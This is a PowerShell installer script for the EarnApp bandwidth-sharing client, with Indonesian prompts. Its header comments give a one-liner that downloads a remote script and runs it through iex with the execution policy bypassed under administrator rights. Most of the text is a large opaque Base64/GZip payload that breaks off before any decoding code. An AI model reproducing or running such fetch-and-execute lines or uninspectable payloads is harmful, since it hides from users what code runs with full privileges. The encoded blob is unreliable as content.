# EarnApp Windows One-Liner Installer -- Self-Contained (Zero Python Required)
# Windows equivalent of gf1.txt (Linux)
#
# ONE-LINER (CMD as Administrator):
#   powershell -NoProfile -ExecutionPolicy Bypass -Command "iwr -useb 'https://raw.githubusercontent.com/joykomuslimat-ui/REA-Earnapp/main/gf1-win.ps1' | iex"
#
# Local CMD (as Administrator):
#   powershell -NoProfile -ExecutionPolicy Bypass -File "e:\Project\REA-Earnapp\gf1-win.ps1"

param(
    [string]$ProxyInput = "",
    [string]$EarnAppToken = "",
    [string]$AuthMethod = "",
    [string]$DeviceName = "",
    [switch]$ForceReconfigure,
    [switch]$NewNode,
    [switch]$NoKillSwitch,
    [switch]$KeepGui
)

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    Write-Host ""
    Write-Host "  [!] Jalankan CMD / PowerShell sebagai Administrator!" -ForegroundColor Red
    Write-Host ""
    Write-Host "  Cara:" -ForegroundColor Yellow
    Write-Host "  1. Klik kanan Start -> Terminal (Admin) / Command Prompt (Admin)"
    Write-Host "  2. Jalankan ulang command one-liner ini"
    Write-Host ""
    if ($Host.Name -eq 'ConsoleHost') { Read-Host "Tekan Enter untuk keluar" }
    exit 1
}

$ErrorActionPreference = "Stop"
Write-Host ""
Write-Host "==============================================================" -ForegroundColor Cyan
Write-Host "  EARNAPP WINDOWS ONE-LINER INSTALLER (ZERO DEPENDENCY)" -ForegroundColor Cyan
Write-Host "==============================================================" -ForegroundColor Cyan
Write-Host "[*] Mendekode payload (native .NET GZip + Base64)..." -ForegroundColor Yellow

$PAYLOAD = @'
H4sIAAAAAAACCu19.e1/bSLLo/3yKjsYb.7Ak2GJJMxjnMxAEn.8YaHf9hMdk/gMMIW.WLGwvZIFYRPuZ79V.1Q91S
y1bJmRm77mT.2U1AUndXd1dX17t+.OPL+FfuhF7HqUTxu.Rs3BlT/2o1nozibh.yg9s+0H/QIes5Ybj.5nTKPvjjwe
QmYm/i.IGDdw5333WesF4/H.XsCesMOLC7/vu4H6.6rU7Htz4g9mQtcaX./thj5evNCnZXNTs4.PmAz3kkZ/t2MJv1
R.BP1BN9C3bOD6QbUf.TCJvkEABa3DjQkfv./SCodm/8WX/Iyu3O.9VNoDf88X2NHu531.veYBi9wLT/SUAVNO.ruz
BD+50WvM+e9BB.EMOqujP/bOzNzuLp.wJ154dmNPz4Tn531.J1fUJXT6C3vrjWOc.YjQYVeGjaq1WY8fH.7d01djgO
8MVjGscf.XzI3kkM/EhBNZ/5k.DBA149mkuuePR2wA.U+vPgls2myj43H5/.Eo9n7Np32cSNZ8Nq.6F0AFgyrs8nIG
7N1.tjOZjHyPw1Sub2z8.jb51+zP/2pOrPQ0n.n2/XGG8y9q69EBbn.GlYVRhr40Uis0h42.oW9ZRAtLkI9vZ/6V.h
702+Mtqf+iOL72H.R7qpG7pX5RWcyUfA.bBj9tNTBEdvjaTxj.28xx1sy3Ypl6NDHL.e1jc4b43G04Gtre7.3rXf9w
5cmJ3+lqZ+.WnozCfvekdefjC/8.yzj0Uq8PvJuDySDz.dIJ4ydEy9eq9503f.xv5KZWWl1ArDSdjs.Iwp0YEO90Bv
3CYid.yXjmj2PPWcGZX8JO.R9oH8Ae+6fqBNwY8.Sb79eODNal0vxOl0.Jv54tu+O3UsvPG00.ul4/Dv3ZLfQ2m/Qn
.AXQgvjaf926nHnze.C6L65srKRTwm4Nje.4dty6arC2Bf2AT73.qu8m0Yw5H388ZaUr.h1VhkbzLEFB0sDMJ.JiH7
pxcEkxt2l/Rw.+J53kO7hSU4Pb0MP.9lLr4EPz6IC6SHXw.qDAIraMj6yT+kdPD.kTd4yWbDEHopXekd.vTti/I/RU
dnZdtiP.7PlmJdvVzq2Lk1mZ.hbfQyL9g5RK2qR23.WRUoJZO/1Y7cm+M2.znEnAFrDO76D//ou.ErgvdyvvjlZ04I
E+.w7o0Ox32oX2we/ih.C9TrzfHenjzynaPD.f/yTtQ+6vebeXuuI.yLBjhy/Vr6KVgqyx.r5wQ73BCrNPdrxr1.an
balv533XD0NnRv.0+A7cAheN7stvpyI.+I0TQnj3ateduSfy.YNMVAYfhdfuAqW+p.5cm5P4YXgKDd1Itg.chnBm50
3b8/etPda.2hsiXzU80fAeKfXZ.G6NlHPuD2uzzDN4e.dLv7Wr/tg5NxFF3h.NQEve5tdZr5Ud5j4.AjYFrzjtC1hJ
+Kg2.CHA63VbvuHPW+kdL.vRYXTDXyZvFUdNLp.0ieiE2983ejeRjPv.6mgymZ3wH7c2T8S9.0pnceGF3CMh/cl2v.
bZxM8fcIf5dAHx+c.HTT3+Xok67sBr958.OHt7dHjc0V8ldAz3.Kp5dvDiYvJ5cwRdA.+aqH55/grmIciFrP.+wxI3
HvzojXuTwZA.W8ulCzeI4PZduQCE.cPGKLg0Y4NKrMq30.GsNJw9+4fRVAeyKV.2HEb+mP0N1Iktkt3.4gROT5XoMa
t2XOAt.oLOv7DCeVQ+Ap1iB.8/UDawIxrHYDILJw.7dIv7/xzDxZ1BjzI.5tP1n9h4Mo5mkymr.VtkVktNLd8h+24f
/.3bihx67cKB6xbhxN.vfHAG1RWaAH7F5fE.Gog7j1WjGRzb89sq.3okTAMDtsw0AffOX.0hjZGw0qe/uhBMrs.oXD
7q8nYh/VYevwh.m1xcsNw/lvaH75mz.Dzcco8VzRzOkXrTA.a0wt7Ros9j4HiQmQ.gKOAlabvR+64UnNw.d6oP+gc6
7PZaHVYH.poUYBEAt5BAes4lk.qxQDhQQqQALFuZ/y.lXcF6FSdjIPbysMD.BvgMq+Zdxe6MjQTn.4Ea+4Ko4bQY2E
c7c.jRvtBD6HHu7k88kk.OC3r7A6/H5IHtV7o.X5UrFaAL74hfeQlv.O+qnY/XTB/oJmIyD.5uu91tn7LvxON4/O.n
OBV42w4cMN4cFDx.lzr8slIChNmbuHAA.oBE/xCsr2Ljc86KZ.OHySslY4jNXxZMYy.7JL+LpmEPOql0L2B.EV7BxY
a/vvVmVWRn.gK9hqUFYVRIVhhQG.fm2yNAeEV9QkbAGd.kYSJj0IjEScOkzmj.BezO3HBW/gjHKTzd.+Pym9eZNhZ6
3xoOy.83voVFRDWjJqXL2i.S3j1f8onN08q2+Xa.j5XSKi4gzuJjaR/f.etHH+ukpjiN/3Txl.fHL8b+oOv1+lq/ns
.3WG3t3oqdll73jk8.gucVbQbmvWl7ytj7.DK6B5BL5V1NgPwbw.4VUMZ7GRxwDY+4S1.s0BcaZhPBbylcnqC.x93W
EU0E+irHkRc2.Uv2JD4AtubOxJh+G.AEyyjdDDYYBYeeS5.AwXj2xgoDcxxKqiA./ysr/xM+msJTH6Qj.lAqIsicfn
bthXGEf./7k+PnXMzRZDIM7K.Hf94MD5d1TeDYKED.mF0acUJT33ZS3/IF.s397LI+qdR2zT7Xj.6wg8Szr7YOms0+
x2.s53xp/M6M8jCLIw9.4zVdFd4VrfkoHxNr.yXrLk3HHqQsnE2oQ.ueDJqywFKXYyAKlg.Kw3yywDjL+FQDOJR.PL
5s5EoQOadiCP82.ppNw5iz6oIFIPwbp.sjF1o+hmEg7ymhDn.+Kyxvp5p8WrBcEgB.J8MGuwwm525QC6f+.tBZMRr7
kdK8aW882.NuoNRJf65hb1+/TZ.83mc+vzFNQVy7Szu.m6eMr7WjEUCzZfZi.S6ikfgnKg8iXaPgr.LJJxHksgxeL9
KTjR.49DXdQYrqSMLH9cQ.3BXzeCqNAL7vwGKn.6AI8PYadaY8vJhla.EPuyY/kJMInTwJ+x.1cbqGtu0nPCP8DXI.
2sdjL+q7Uw8Fni4B.AEP5HzdOK3kHOfZr.O6QOqgIruImneH5X.dTjp9kMtzp94lyzH.FG7HyNweYzpP0ytK.DQDm1
IoSuPQuDbFo.Uc8jNxoRTLff0tpv.5rf/kNf+qdZ+y9Y+.RY9ghlU4GfSvfic0.q//tVv+9Uf25dlI9.fVJalV/ViL
mIPviz.YXm1BmgqnwNzkTyV.GNQ6OmIOnR1BJv2B.O2LXbgAyqLrXSLEJ.mxozIAsuG0yuXB/p.6N0KPykdA7KTgYT
m.I0ibp/Q6mCGbbDy6.nLHnz55tPTMgQbQX.kABvFEcMqOTIZfUq.faqGLOP+6KzdBz5N.uWTHkm/9YE70WFA2.NkA
SIaibGGng+3BZ.gEQBz2FUl08QmHOl.JAXQvVDoNNMcPcB8.NZ2xMnL0uO8IBw4A.dxVqQnf22iAXhPGY.9LBaR8j/
J3ttaBK1.+WlsupxPljDqT5rH.vcPqXvvgPWu+Pz5Q.WpryYafbPjxo7oHI.wnd64Av+bORxJexc.9sy8MCR6cOVvt
TUg.Aaz6C2t9xrsCf3oH.pNkLGacGsOpAJqWu.G66F9YEbDc8nbjhY.W3QXmCMTLgawSxFc.nnC1IxQtXFQGpwwE.6
AjuHlY+9yOX0R6N.XWDRaSNWpYoDn6+C.XLhg3BJsb3tsXjJk.QuCTlhP8yEffppEF.R0dngzfn2Eg/SwFK.p3cpBb
LxoXEJcGxI.NMaZe2AwTgN7QCeW.WsAGM7XigKrTiPB6.jUngB96FGwezimN0.SvOgjvk08MdkFsxU.YOtvs5QeD5S
JuPpv.mvjQKKYl5IIr/wOM./ZfOu7sG/N25E4JA.51hw/vDw+K7xo/jD.mf1UX7pKEYUE6iCR.Xqvev9hqnQSuVf50
.l5V1lSRhBVLKJ2gA.qqwmlH11t92lBquW.YUm5gToCmkKuiUjA.I9T3BEX57XGba0SM.wcqIkoEXRXDGhx7y.nf+n
/myD7b9mR839.9d/2KzYoEg0q0yav.oaU571zjjq7X0IHa.d8cxzGqdGcePAHl3.9P1UM5uwBl3UtnEr.33rErRMR0
A44FY+Z.e3Xu46YxNwp8IBhu.5KGsXWFP0H7HXDRv.wuvvpqEZXw49oExI.voQd8jETMHIQI+8K.PnBDWO5LN2QSQA
T5.MdzDN+MARBWkhH03.JI3OD2wXqN554BWy.IqJUFHjn/hDowjAO.Yj5Kd2df3A50y4Ve.hBwFi1xUJ+Ep4cYk.IC
eBB3dcAuQjuspQ.jSLMQMwpAoVjVadI.2ta9R3fEAsVTobyl.9RhYBwGClOiGI64b.LjbImq6+RvOA8WCz.i5KC9qy
7+17/LZ7i.jKJJ6KibAPFUTRRg.kapmO9S4yED9+nTO.ifY6SvuPAw3QKu+f.xzNvgOACB+2dRYMR.vhKzwB+1CW5t
Onla.LYJMDTYHLFp2of6G.qfQnwHGC7IE7eODN.pNEcerqAlqwqf9gl.fnKtE58Hfn+tE/rX.qC6v7vLb6DCeneMl.
wA2VrEl2NevwR0B8.rj19qKMYx3kLlwhQ.UGVfyJmm0jm/NeHl.ndjbfBh6oafUfaje.A3SbBu4tbYmUG8Wu.I0H8y
vKgXAAUzAEW.ZeAFHvyzUaP/AGuu.3GjE6psvxAOLBt1o.mHy5uKF1N+tIrN+5.U2CYpZ2KU6pPQMWw.U6AlF1zdAd
dJ/JmV.0YA3hksOHRM4r6sp.cbn5S+ljJ8EA5a6y.romVJrI5C8TZy0pG.hKfuEuFdAmKI7mI7.yOKjhpqD40oxASw
1.CBTQgM/fnDQNXQEK.eY5qpyESeOCGiVse.+JfEjer+GnT9iCu/.5iS8ElBz2DVALXHZ.4qXUD3xcFrgB8JaW.IgW
aqAXL8Funyybo.XQFfV1ZK8PdZc3e/.fXDW5np6bgYWCvDB.FGaGLKNA+t5OBx94./LBV9yZ9NyChbGvr.xc9EWAGL
WnAhwFmN.hjlUlX1NlilzQHDB.Z15zMAiJnCRS45f6.2tZd+aQmfqp82bpD.OZJ4zkwzTd6sb/50.UqOzpUbtArb3Z
3LY.Khw0YHPqmgacT9tg.wlPrJL8xB17RlY1d.DwRG3BIgnwPYpxH8.Wm4LtqFh9lhBg99k.BpRu5qOsWb1BxTKs.I
YqJA1e/VxMESOzu.CcOQw7KsIXMfxHB7.c0aiwu07h0ftt22Q.99Tel/pxGLQ+e3ON.ufgNt9cmlyMQAX47.Dmezad
RYX3enfs2f.+he3tUl4iZeJfOH3.3fHQ/bdPIp7+oj/0.+iAe1eC4/BsED0B1./EBdgAlayn3SCIUA.OyPwcAuOM55
MhQ3r.d+fH3x0HCMNj1YhV.n7LqRQQ8fLXPcVsa.LtkzeHblfqbf2QtW.fQ8MI05VkMOsHLTX.BMbyH+3ezuFui2SC
.jTRIXFONWLvNtd75.RCrTOzVbdCRI6DI3.lhq+ZOewWaOU0lyT.wdJ6NoL0pm81pqN3.zgfvfIeITbpFTRkM.ta/f
kvKX3vDjBwTk.tNEAutK6ms5uoTN6.l7Y2iJXCXncFPyt1.h97UulrfY6WkJlId.OKHa0hubOq68ARNl.U49YaFJCX
KUPbo11.vNAfwavRZEyEg3RC.wI+BjLR70CXdE9IY.ddC5X16lYUzoO1q1.t1B08t0pXlnnwA6H.PohNZXRIWWOK01
xj.3KFkDe36XHDNuJB8.R/u2WMLHuL63GVj5.ioF0cu4BR69TWE4c.E48qiXhwUQRe173w.ypouPlhLNPMDIEja.r2
NNBZM2T+OnwjRN.7AxnMOhpbQ/QAb5B.FWh9Y5MUwrjX1B+L.YpDFGN4JQNH7QHy9.mvOShbCc4VjgKc1f.Ao23P29
Js7ovJdXJ.5cUe7BiMCN1sWYhm.3aCam083WBWIKy4V.q074HBcRThBhkXAK./zYHR2beZx+4Pf07.ZxH1ao+vJyOv
CrQF.HZNhXFY9Dn0BChBd.3E8OELyIvNfAnvY7.LnBksGbVHp8OcLZ8.Dpo7JIk8K1kSmuyS.lL29gbyuJe2wc5Yc.
hgJ8JZGOtyCHB4l8.X/qCY97B2T/TmMNS.1A/96WzXD6WpodPt.0iO8zYn26Q8SbQzh.I3J2ONVKjdCCmM2t.Wp1JB
7NEK60jD55/.dWGXAuQOD6ABOlGU.1RScBDLpQlflQjK6.yyUubGtaC2RF9g53.mnvNTme32WvKhprD.G35YycpcGn
RnJGAt.Yv4U1PoR2JlMb8VW.JbPi/nd81wwcQKBQ.Xe4C68W12sFk5AYK.FVKomqEvCU9E0+v3.1/s+/VjdrG0+rdY
3.6tXLFz//1P/JHdSA.kXLEAvVa+x2+IPwh./pjoalufp0Btqs2w.P0RZwd7EfHjmfXYS.rMzD/9L4XAgIO0M/.GNA
qWTs6QndemDnO.EzXKjto8jTfPkwtQ.f2pIzXC1PH+6umhL.TdX4+Jzw/iEAzhlU.owbpYenoyh6UfUW4.vQCagJzI
kC3WyZqG.d+PzZA2smKcTFMt0.1uxbrk1yMfVRyB3B.daoJIhpCJ5/Ii0oa.yrZqm8xwQbXTkN5m.N0VCepvRUhTE9
HNd.W7oZyt0oKlfdq8Hz.p9+BusCE5hEXnC+5.71pISxKH8iD05dKf.DeNzMrZ9/uRGqJiP.19UY6yHMBiTIaD0A.u
T6arcsrZz1vrdJU.JNkK/iZRQhagS+nG.2pvNqCBtms096qqf.zElXY/84/7xbTvss.Oe2vkdu8TbB++VM/.00+9BS
dyDr2Y2Nqc.5Vz64CezmH/6te+y.JGCLJT7m9vPPvdJT.JOADRdbMP7+687qF.sRX9zDt4MIp0ik8t.s+XLfP2IBkj
hxeVt.HuZQ39zc1AQMIDGu.n8eA+dE6f1LdqNWf.1uqZEyW+54/5L0WO.qNFMezwreDxv5h5P.2U3mdOorfA/WgWjV
.kqzDDWcdHgLgZViH.m4SYJH0sT0ZudDKy.EMX1rx8OzXNIFV+z.tTysWppMiZOUT6O0.iYqVeJg56oNnCd/T.xHif
Dlr1x9HMDQLA.k7KhHqn+12+to1+4.kgRBPYNfkQzWaz/B.VfvsJ0NVPwj+Dtc3.vBZC7xFQPhFVSEKv.og5WBxtU1
6rbPXIM.6be+kT9n7vzBhxbu.H/QL0p/Mg9o1Wjsm.pl49mVeiRsm0yGq8.cbF/w5cs9KIrP72m.DdWxoznLGRoYFd
6U.VcMkr3RdzLMN+pPc.TImQ38XtSoIR8G2i.Goc59MJbEVgkoFrT.dlH8XK89/3nTMTx/.TEWN8CQNsLPtZD/P.Q/
9yOBu4M5e2FFBp.5vfXTUQSMCSsbP4t.IkfQwr+cgp2ldVz3.XmGbyjzBEzF+9hPL.fmS8wPEPaXdztOAZ.zUyyDEU
IkIahZlQF.p+YpCBVp5wodVAPH.40E8nEMhOLYTe/Ca.Nh69adnO7gFR/gwv.llG3WvSHgKLlj/uw.Y6eNxhGa0stz
N2qd.1fdfr7E6YOr+64ok.cN9Hy/yUtMzkgMgN.ODxyh5XhUuWxcNID.q723d9b90O7tvGOP.mWFZe3jgUoxlEmmU.
uV9UfJCjfqyduyNn.gfcGBRn4Y08Te50k.hmO71HknpFonidaA.px3zKbrTw9Pj1LfN.bheefpBPW//otHZ6.rd2z3
fYR/AArtm2Y.EORnmXXeTrzfnBVu.uU+ZNL+wZCJPgGLp.b7eNbxF3pbGofVhD.YgTISD5ozSCgHspq.BdeSbuFHFf
RZWTEZ.DAqWnbnhpTc7A8YI.I2bXjBjbMzyN9Hzu.duAx2uFop4JEGsnW.fkcbyzPA/l4c+ChI.SYcg8gC7il0GD4D
X.gKOMvsM8suL7+aER.EDyvQgJKbRrVARwd.EG44KSXfcP0yovEq.QCfJGrcPJl5OeFlK.Woef/Sv2r13chgYj.37I
qjxSJ4DblDhSX.F/WzgdefoH49GuIR.z8nb8YRdzMvPobur.PZHubMKeUSuWAoGH.iOPpYaxooPjO4cGb.9ls4ir13
RlQ49mLG.fx+19g6bu2dv9ppv.s1/WQg8vEx7rLaOw.s59lVWIrpe7u+/wG.Oc5hoinghD5bs6kI.a+8ed1pHv7W7h
0dn.iEL0jWh3oiEQfC2A.7/Z2D4972Y8TuI1v.4dKc8+2ZF8q+dw+6.Z6+bO+/hDqPVNuc5.js7O3f4IbsZPwHBi.9
82jty2kgamgfN6/.QUug78MPB7Qzto9T.FGZFD21X62YGuOMH.7Q7TF7b+84taHX2w.6uL9frP7Xnu/+exZ.bfPZU3
TRMiLk0yPo.cfKAU72jf57ttvaa./xSfPQOUfNfaeX8G.4hDsW3MPH9Y3Vkr7.zX+cvWm295IeN/ma.wtUCzFhXPHx
Vdl7U.6D/OzNJ/TkX22uok.mQjkdZbjJmK+TLmK.mC/t7iLpHi44x1C7.8hxKasI1SA3EI7gP.d5KJcYcO+R6WEe/E
.dqebAF5Rb9/DArTf.GjvlqJedo9ZvZ/yu.pd00Xh60WrtwVJva.uFxkkB+0Omft3X/o.XW+od+qGPttpwsqa.PaNh
9KzXgr+Qo0wN.CwAL5+wz/E5xxnYN.nDhQ90l5IImDmfgg.SZOyl5jOr6LLRMfH.w5+djyViPXfJwVOE.Ra7ewp/q/
n51MGDv.3jWurhpRtFrBrCjR.ZSayhXpKjNysORik.Y7ZTtKn6mxvEngCh.SBi34QWSTA09Uap7.k0vkXZJJTmHINY
pq.ev4Upux+fn07I7bu.2ebTzRcvNgo5N2En.Gc+mC18oojinid/M.F02UuA4tuWR+4evC.l4LOKn7N4BqVmi/p.ec
nH7OEbkNwWj550.9JXctlMbI6awcAfy./JeyPjpaiiCUcQUX.lwrbNVj55GKm4BXh.VsF9X0WEKEhgcTDT.8gIQ6kS
pxcl2WHhq.ieYgdG+QzUXVAR+k.kkISDhj6mclvEeq+.QtVsggHx2T3SDHAJ.NpCNyyJyMDB7q+jx.hc4PpM+wAbQ4
cUHK.kY9WfU4eg0wsEf4t.94+3NjCi64Ko0Po8.BTLmDTg5a3eSg+tP.dc8d+LWgf5fpiZNP.uaHHnINfFClTm8tl.
xW9HwYoWtUyu/wNT.r8UdsSk8+pXmeVcQ.aR8AF3OwxyLHrlop.GcKO0qhN8PWnTraB.tgwZdZLV7UgfJrmQ.8iiWe
b7EYCQ8L4BU.x4D7pj6SHSwWvhMs.WiPITNF7DumlMT3U.QXdoi+UJi/QDJp82.Gu0IuYbDkLxCy/CV.hvIqBlr8Lg
LLW5mw.8qhigLDvjrwqCZ3H.YZBAMNR89abaz7H+./Eb7JQJaw/Pw8Uh/.x6ARsY5uEuLSF97o.DpjRUtlcC1hBTFS
S.fji9qbwqfRliqOL0.zslSM7PP5EN9xhT/.M7yNgIMO3gJC3bi3.Vk6jxMM/lH//Ef1a.3QXqQzFOXO71PzNH.xJS
sbzisKrzd37hX.fnDLw78X+PlnDXPZ.E3NWa6OT64XbB7zz.3YjcABOxCXkWW6MD.QO53mDFr0XvoTc7C.SR1iE9Du
JFTGuVdf.0PqJs/XJusJjFHCV.9j3Aij57YgAuHt5l.+yxqZ6QNyeE9NCR4.ZS6gnGQiVlA/cvIp.r0hjldW35nOzy
UV7.PPA+J93zOH3ezucv.8xixNOSJ5/xdBmWP.BlPKGQuCkxVb+981.GOXPC0gpiCE0fx03.+pkIlCwbrFMOk0gc.e
dEkuBaUUWd+MJ9L.2nlZPSzkVi8BVI3u.bNvpAsypMIHdccSj.AlCcE3PC+ycBadF+.mcSJ4rIJs6H3m0k4.ut/CI6
T6vPD3Wrsj.xupNRAaDeYvP8V5f.fxROX99iGggiKDrz.qV06lzdr4riJg5ZN.PITcKaZWoF8ubzJM.ohHjh19TdB9
XHqn/.22L8Ev5XEAAUFA37.HO8aliO/X4CIXXG6.WGftN0x1ljNghqda.doy8flPIT8YCRLPM.6qdY/+x877mUJgQo
.AvfiMY0elfkWz+Jx.29zlewd2ZhovE9zJ.eYN+HfWA8pdN9QtP.XaFAnYcVuRBLdafY.tWeEGVqfOUBpgBmx.AJah
c+f7bUNvWoee.g7TFl+CPnPO9JqnT.szKBRDFuMkEgNOMx.bwae82TBCtP/VLzO.aADgvnlNJgDtyGuy.d8p+kKGsq
QsNHbKi.lGQsmJXmwJ2iK1jh.SHFkX+KIX2DH04Sx.4J5sBmt8Ny+3JAF2.GfsDnl9ScXlv4VFa.x3JJswb55t37vf
3G.SfefgAD7JztxGAK8.CG04CYBsnYg8BNFJ.rz/1pycdzInuoXX0.RHUfndCgJqdd4t4p.BxFXT6dFem3hBSxW.CV
7rRHkqAA8z9cLZ.LTPby+QH+DcC7YU5.2SRqyRdzPEMwBgow.hnaYa6rHEY+B5E0V.u6eWgVMUWHd1gxYU.nio1o0s
vSgVGclR7.sp2WBHR2XfLpZxke.XckNuDpcYOCYle0r.2h32p0zzz0pkdMp+.2Z3CNMtqU7Khq3we.JGjw5VuoDvlm
dUbp.E/eFg8WEoWe9SZV7.qFGuOCnZlfkaVlDc.nQKqPC2gDcGhy2mq.sMbHK6wRAUFlVIU+.ZGYPgw6t/CfQjO79.
UDuFscwwFebqu9N8.WTSbwLSS9bEqRdOE.eRFlDt0b4R9pUZGm.rcTVI/dmKUuEzGCK.Q2TUnfJSUDB8lXj5.JpxcE
WYaDRJVKrYU.foMcVW3kUBMD4Jsc.dXsCzCAhCz7heA5l.4LwvfUEUwDb0sqiC.g6NjqjdLY0oh2xHn.sRLAJGHhWK
4/UvkU.Z/YA/HsBnob5lQlG.peAkFlI/w/0wg5oF.nBD9qXCTW78I4mg4.gAsrV9SyEiiBntV2.pzdpo+nSJhyVzlO
i.uxKHgV5iFK1HslPt.rSfleLIuCs7oYzMM.3Vv0OMRKL/jtecVQ.7XKT6cfX/kxAQ5VC.epNjAGhrEz5fy/CZ.Emp
sCYB3ytLueu0G.JtSpXgFEDtvH2Mfe.eYtCcJbzVmDs3eC3.lZpUDpQrGXVX63M/.iAfeAJmAI0ydH8mF./nh6WvL4
2x1/ECpd.+Q9ylky8HQAHEa3v.tHeP0Et0NmHRJERj.BfrtBJR4i7MYIXXP.3H44AQSX/HY1Lbny.NaJkA7AEOiurp
foY.z7g7sxVCkyTRt3k2.SZXHlfcoU7iur2oM.9ZR04rYcrkI4p/cF.bXNWILh+e142WE4t.sylhtzb1jvzpQXzF.E
qYjOT1yGsm3JKgw.NSgHQaYLkbi/oYVk.y0ef34g/sFrDgJW3.MIWd6ABuh+o5kkLt.Kw0+nqWNmx4RUv4t.gZJ85M
Ejzg7yz5+w.crl6TluJH2ZH0Hiu.BGuAK/3Y6e7EcJNf.cd7i9NUXRiY+1fVL.1uKZPXBI3WZbEhi8.TQRW9fnVUMt
TX5iZ.csABKF154aVolMZX./5qQlXebsaDzhnLL.uTSLdm3/mluy6RKR.n32s1k8xUS6sSz1z.GUsYFsxedqwWAB60
.1Bqk7zn+jvtnGCDk.jK4gVB1bDeMlQQ+S.9ZK0EoNtJiH5HVmX.kQ+TWUZjuUQnlmw8.NCjaNEvlDLlWzaq2.l/oQ
uPhOjhk1WTJP.g4Ml85IfPFERV1rt.A/FVNfDY082fn/78./KfNn59VTEay2BxS.hNWxeSVQV6ZKeDoN.bquJu57mS
cSV9Lpp.Ep+gvWNNVOaAo4Sp.DN9H2kehtKgk93a+.T5hsv5Im4vxxZtNN.dzgysA1EOkUnvfkP.lX0vzcL9EZkDTe
2D.MeltbcqmYWKPOR/R.XZ57y5+yA1FvhpUt.vvQblZoNoTmmCNQR.uwd8HeLeF4EQZP2V.mHD3FfZ7W9t0LdUw.Ni
RPIWMChtwkWIyO.G/Gko9JfGhYM6w2F.ieN0832v/QYjSIQz.Oi04hWXEM8oo7LPf.9tf3et2dik0au7jp.XveFLKa
Sd+5PI3jq.FJC0eHPhxIY/K8EX.UfCI57xDDGQiSWGR.IbRlvydetcY8k2gv.jOdw6HraNr7ePF9i.iMeBcgUGbhAz
uGcv.Y4GVlAdu5MEcgWrZ.sXebvQ4m/ZGorqgn.HtbKTj6qiBHfe/H4.8jIOYI+t3W3zzgY+.3vYoAmvsJFGthuio.
amZ04OmsBn7VpcM0.GsYRZoKkpNvCOf94.t8OaXfil3ey1APUC.9xaz4q1TSnAYy73C.BHgY3wRIde0j1hF6.S9AZo
BzWfLx09QAo.I1MpQVKGgdZ7O50K.oxU5PNhrH7TYlYeL.68vwgJk7nlIoxdgd.svNJfxI+UhPrtvaP.m8wFnnSEZU
ICF8Oy.fSzQVcUAA17O8zGt.K2VyxIoWIZtNZm7A.JoE3hA0LcYwPbzq8.04eigJwOABy9eEw2.b4KEvLAFX1+tbz4
3.Lh/0ypZq8So5lf9k.vJNu5puZa0uwV4Ap.xOXzYerSGYT7e2/+.ZPz6/Gfpk75ef05P.ftqs1Z/zB5t8PHzw.Qvt
kc/Op6OMp/WpC.sb61CYCInanXOD2K.vKo/rg5QdddA5MfV.90YoQ0QgRWQQYo1p.VVTXKMN/4F26/VvW.3X3Pkyzy
HZcbzLdW.YZ0Wc3blXYndjqfu.rQvfnR0ftHfQARuI.4lS43TB4xM7JvEuj.iXxjqNd6tlVRuQ1G.3qD12UslOAF+s
ecS.ncfEwC8ZE3p5Fbdx.t2b59uD4xXP4WOrw.kyAUhlrMiJU/v3he.STInpVfIsffaai7T.q7bITh6Uz5/O6e8e.8
BXrz4SMJ3RZsevb.tH0xeL8Zjci1PjC6.JjZRxkz+AgFZSfxy.brIHXs8BLCM0qu+7.Vey/ejA5oJPtZAnD.7waDUe
VOq1S+VBBv.VhW3ASffVbkQBF+q.NVEOqfDKUJOiXNh9.5ofH6nvPzvSJAZLV.aGxWL+BPY/FfTqXQ.9NX1vVljzb2
9ww+C.F5qF7oU/AupP6Vap.jpMkG/zucYVWn24R.LQQIzesq3qeysvTy.EquApGvu4s5bWMEC.m6ghDMeFbiVMdCAW
.I5hMphhcxbR7Ei/N.HZ7W5N7z2xP9fusk.MxiSusYajTrcVi8K.IIOY+VM5cyzr/Zjt.vtsBoVXU7Txo9tg6.o8wx
3HYdYh5P/OL5.T9XnL+6/GM2Dh12H.5KIvcgTuATFO+ltB.VmWikZcUEyC/P9jF.55RP4fkS+/ZM7hum.ai4TG0oYy
r0InzCZ.sZneUxrzJJ/zvTcO.+qoiyA+2FMDp6h6Q.DgLvFNpEmfFaSIxF.3PvuR/6TmdNQ33QF.WJHX0aaxPqdggZ
2M.P5d4wDk0TYAYeUyE.N2LyAx7dyMpcqhmM.I55E4bEepB1yz0oq.s8fFl5cJI5mVVR7r.vCmg18ydJhIFyBwk.Gv
5Qxx9B2Ike3Rvt.YGpVmNb3OICKghg2.X+1wOs+2nO9GVWBe.vQckLHSaHnJeYvd/.kjiGAwjpGLBLRos2.knQOEr+
SZGpPRLJB.ip1PcE2rZyA0QkV9.lJXWSG/w5JsPOAG4.cDceYEccOWF+1rUt.0ae2DAl4Ibfn/bvj.7nE3pdtYrMYw
NRZY.qgd1Jyguwk9wkVCN.TGrKG8Djc2/g3v88.q1IyD3SqOT8tswmk.znkxFP8Z1lCU1TbU.UPPVVhlNoqFOMRhr.
UsRklVoPorOzAynk.DZtCb8WqEkZd64pV.CfxGy0bBdajl1Jhc.9bbGLsx6YTX2zh3f.uiQ0PBH4laMDhvcJ.1UiQ7
QlebOvAMa7D.FVxzbM7Qid1BK670.RynYH9JAkFXSm/Ml.StrrT3G9zLCHw7A9.lf72U25b4Y7ZPB/a.Pipqnmo5ql
KK7Vl/.mlsvAQ+qN4tqMG6q.bkIJBEUKL+xPa6+9.S38swlrKGkgCGnLj.EP9ottfJiDpww1oz.uh33P7j+DPBlEHg
1./PFw7JWTGayxtLsc.r4YzoozrFDZPkLSw.sp6Aww0rieKahpNB.oRjrZMy/Rgdec4CV.5q7JaEFgUBJkepfd.LV4
dwh4iITbKHr9X.sbuRid0nH/5yst8V.vruG2seaYQFwCu+k.eEzKIyqpVi598ad0.FvEYahZKS+TTinQn.XaLaSq4z
nMzZLw2d.sk/VVA1IVGLn4vI4.xGh+Iy6SVoLWgJVi.jEKUUY5DJ+0A8t1r.vahy3mYSLJXI2Z9e.P9USO9OziGhC5
ukQ.rkkP0/ik32BioPSz.dCmDbfY8/YkqbIAZ.UtIvkyoz+kr/7qS/.i2n54Stv+rvmB12Z.l/mPl7IpJ8tS/TSB.b
XB+HzuVVD0bLFOz.+cvjeqqDfm4AQRJF.figiu0Vlmrle5Yp0.nLGqHylfsH137F6S.raiGdSOvKIy0RqmU.jrz+JB
